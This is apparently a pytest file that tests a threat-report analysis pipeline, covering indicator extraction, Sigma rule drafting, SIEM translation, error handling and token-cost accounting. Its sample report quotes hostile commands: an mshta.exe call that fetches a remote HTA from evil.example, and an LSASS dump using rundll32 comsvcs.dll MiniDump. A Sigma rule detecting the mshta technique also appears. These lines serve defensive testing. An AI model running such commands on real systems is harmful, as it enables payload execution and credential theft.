"""The analysis pipeline end to end, with the model calls replaced by fixed answers or a test model."""

import pytest
from pydantic_ai.models.test import TestModel

from conftest import CORPUS

from modules import ai_engine
from modules.database import TokenUsageRepository
from modules.llm import Engine, Ledger
from modules.pipeline import analysis as pipeline

REPORT = (
    "The actor ran mshta.exe http://evil.example/a.hta to stage a loader, then dumped LSASS "
    "with rundll32.exe comsvcs.dll MiniDump. C2 traffic went to 203.0.113.7."
)

AI_SIGMA = """title: Mshta Remote HTA
logsource:
  category: process_creation
  product: windows
detection:
  selection:
    Image|endswith: '\\\\mshta.exe'
    CommandLine|contains: 'http'
  condition: selection
"""


def _engine(model=None):
    return Engine(provider="openai", model="test-model", override=model or TestModel(), ledger=Ledger())


@pytest.fixture
def fake_models(monkeypatch):
    analysis = {
        "indicators_of_compromise": {"ips": ["203.0.113.7"], "filenames": ["mshta.exe"]},
        "ttps": [{"mitre_id": "T1218.005", "technique_name": "Mshta", "description": "mshta.exe http://evil.example/a.hta"}],
        "threat_actors": [],
        "tools_or_malware": [],
    }
    monkeypatch.setattr(pipeline, "summarize_threat_report", lambda text, engine: "Summary.")
    monkeypatch.setattr(pipeline, "extract_iocs_ttps", lambda text, engine: analysis)
    monkeypatch.setattr(pipeline, "draft_sigma_rules", lambda text, ocr, engine: AI_SIGMA)
    monkeypatch.setattr(pipeline, "translate_to_siem", lambda drafts, engine: {"splunk": {"query": "index=*"}})
    monkeypatch.setattr(pipeline, "hunting_queries", lambda summary, ttps, iocs, engine: {"queries": []})
    monkeypatch.setattr(pipeline, "atomic_tests", lambda drafts, context, engine: [{"name": "t"}])


def _text_source():
    yield pipeline.event("fetched", 10, "test")
    return pipeline.Source(label="https://example.com/report", text=REPORT)


def test_full_run(fake_models, corpus):
    events = list(pipeline.execute(_text_source(), _engine(), CORPUS))
    stages = [e["stage"] for e in events]

    assert stages[0] == "fetched" and stages[-1] == "complete"
    assert "error" not in stages
    progress = [e["progress"] for e in events]
    assert progress == sorted(progress), "progress must never go backwards"

    result = events[-1]["data"]
    assert result["threat_summary"] == "Summary."
    assert result["siem_queries"]["splunk"]["query"] == "index=*"
    assert result["siem_queries"]["elastic"]["query"] == ""
    assert "title: Mshta Remote HTA" in result["generated_sigma_rules"]
    assert result["atomic_tests"] == [{"name": "t"}]
    assert result["usage"]["calls"] == 0, "the model steps were replaced"
    assert result.get("id"), "the report is saved"


def test_full_run_through_the_model_layer(corpus, monkeypatch):
    """Every step calls the (test) model, gets typed output, and is counted once."""
    real_draft = ai_engine.draft_sigma_rules

    def draft(text, ocr, engine):
        real_draft(text, ocr, engine)  # the call is made and counted; its filler text is too short to translate
        return AI_SIGMA

    monkeypatch.setattr(pipeline, "draft_sigma_rules", draft)
    engine = _engine()
    events = list(pipeline.execute(_text_source(), engine, CORPUS))
    result = events[-1]["data"]
    assert events[-1]["stage"] == "complete", events[-1]
    assert result["errors"] == {}
    steps = sorted(c["step"] for c in result["usage"]["by_step"])
    assert steps == ["atomic_tests", "extraction", "hunting", "siem", "sigma", "summary"]

    stored = [r for r in _usage_rows() if r["run_id"] == engine.ledger.run_id]
    assert len(stored) == 6 and all(r["status"] == "ok" for r in stored)


def test_failed_step_is_reported_not_fatal(corpus, monkeypatch):
    from modules.llm import LLMError

    def refuse(*a, **kw):
        raise LLMError("refusal", "The model declined", "summary")

    monkeypatch.setattr(pipeline, "summarize_threat_report", refuse)
    events = list(pipeline.execute(_text_source(), _engine(), CORPUS))
    assert events[-1]["stage"] == "complete"
    assert events[-1]["data"]["errors"]["summary"] == "The model declined"


def test_closing_the_stream_cancels_the_run(fake_models):
    engine = _engine()
    events = pipeline.execute(_text_source(), engine, CORPUS)
    next(events)
    events.close()  # what the server does when the client disconnects
    assert engine.ledger.cancelled


def test_source_error_ends_the_stream():
    def failing():
        yield pipeline.event("fetching", 5, "...")
        raise pipeline.SourceError("Could not read it")

    events = list(pipeline.execute(failing(), _engine(), "unused"))
    assert events[-1] == {"stage": "error", "progress": 0, "message": "Could not read it"}


def test_short_pdf_is_rejected(monkeypatch):
    from modules.reading import Block, Document

    monkeypatch.setattr(pipeline, "read_pdf", lambda b, name: Document(blocks=[Block("paragraph", "tiny")]))
    events = list(pipeline.execute(pipeline.acquire_pdf(b"%PDF", "x.pdf"), _engine(), "unused"))
    assert events[-1]["stage"] == "error"
    assert "from PDF (4 chars)" in events[-1]["message"]


def test_sigma_drafts_lose_code_fences():
    assert ai_engine._strip_fences("```yaml\ntitle: A\nfoo: 1\n---\n```") == "title: A\nfoo: 1"


def test_all_routes_registered(client):
    rules = set(client.app.openapi()["paths"])
    for path in (
        "/api/analyze/stream", "/api/analyze/pdf/stream", "/api/generate_rule",
        "/api/rules", "/api/rules/{rule_id}", "/api/rules/{rule_id}/download",
        "/api/reports", "/api/reports/{report_id}", "/api/reports/{report_id}/sigma-match",
        "/api/jobs", "/api/jobs/{job_id}", "/api/jobs/{job_id}/events",
        "/api/session", "/api/session/usage", "/api/health", "/api/models",
    ):
        assert path in rules, path


def _usage_rows():
    from modules.database.models import get_db_connection

    conn = get_db_connection()
    try:
        return [dict(r) for r in conn.execute("SELECT * FROM token_usage")]
    finally:
        conn.close()


def test_usage_summary_counts_cost():
    summary = {"run_id": "r1", "by_step": [
        {"step": "summary", "model": "m", "status": "ok", "input_tokens": 10, "output_tokens": 5,
         "cost_usd": 0.25, "seconds": 1.0, "error": ""},
        {"step": "siem", "model": "local", "status": "ok", "input_tokens": 10, "output_tokens": 5,
         "cost_usd": None, "seconds": 1.0, "error": ""},
    ]}
    before = TokenUsageRepository.get_usage_summary(None)
    TokenUsageRepository.record_run("openai", summary, "test")
    after = TokenUsageRepository.get_usage_summary(None)
    assert after["total_requests"] - before["total_requests"] == 2
    assert round(after["total_cost_usd"] - before["total_cost_usd"], 6) == 0.25
    assert after["unpriced_requests"] - before["unpriced_requests"] == 1


def test_defanged_indicators_survive_the_hallucination_filter():
    text = "C2 at applefilevault[.]com and 198.51.100[.]9, payload from hxxps://cdn.example[.]net/a.sh"
    data = {
        "threat_actors": [], "tools_or_malware": [],
        "indicators_of_compromise": {
            "domains": ["applefilevault.com", "made-up.example"], "ips": ["198.51.100.9"],
            "urls": ["https://cdn.example.net/a.sh"], "file_hashes": [],
        },
    }
    ai_engine._drop_unsupported(data, text)
    ioc = data["indicators_of_compromise"]
    assert ioc["domains"] == ["applefilevault.com"]
    assert ioc["ips"] == ["198.51.100.9"] and ioc["urls"] == ["https://cdn.example.net/a.sh"]
